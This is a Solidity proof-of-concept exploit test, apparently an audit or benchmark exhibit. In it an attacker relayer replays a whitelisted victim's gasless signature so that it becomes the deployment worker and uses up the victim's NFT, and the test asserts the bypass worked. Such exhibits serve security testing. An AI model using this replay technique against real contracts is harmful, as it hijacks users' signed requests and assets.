// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_256_L10b1_r2 is ExhibitHarness {
    address private constant ATTACKER = address(0xBEEF);
    uint256 private constant VICTIM_PK = 0xA11CE;
    uint256 private constant TOKEN_ID = 1;
    bytes32 private constant PID = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        _setup(victim);

        // Public getter exposes whitelist status.
        assertEq(uint256(blueprint.whitelistUsers(victim)), 1, "victim not whitelisted");

        string memory proposal = "proposal";
        string memory serverURL = "server";

        // Victim signs a deployment-request digest (gasless flow).
        bytes memory sig = _sign(proposal, serverURL);

        // Attacker (relayer) replays the victim's signature into the whitelist-gated
        // creation path, choosing attacker as worker and consuming the victim's NFT.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            PID,
            proposal,
            ATTACKER,
            serverURL,
            TOKEN_ID,
            sig
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: attacker became the deployment worker for the victim's request.
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);
        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(worker, ATTACKER, "attacker not worker");
    }

    function _setup(address victim) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
        blueprint.addWhitelistAddress(victim);
    }

    function _sign(string memory proposal, string memory serverURL) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
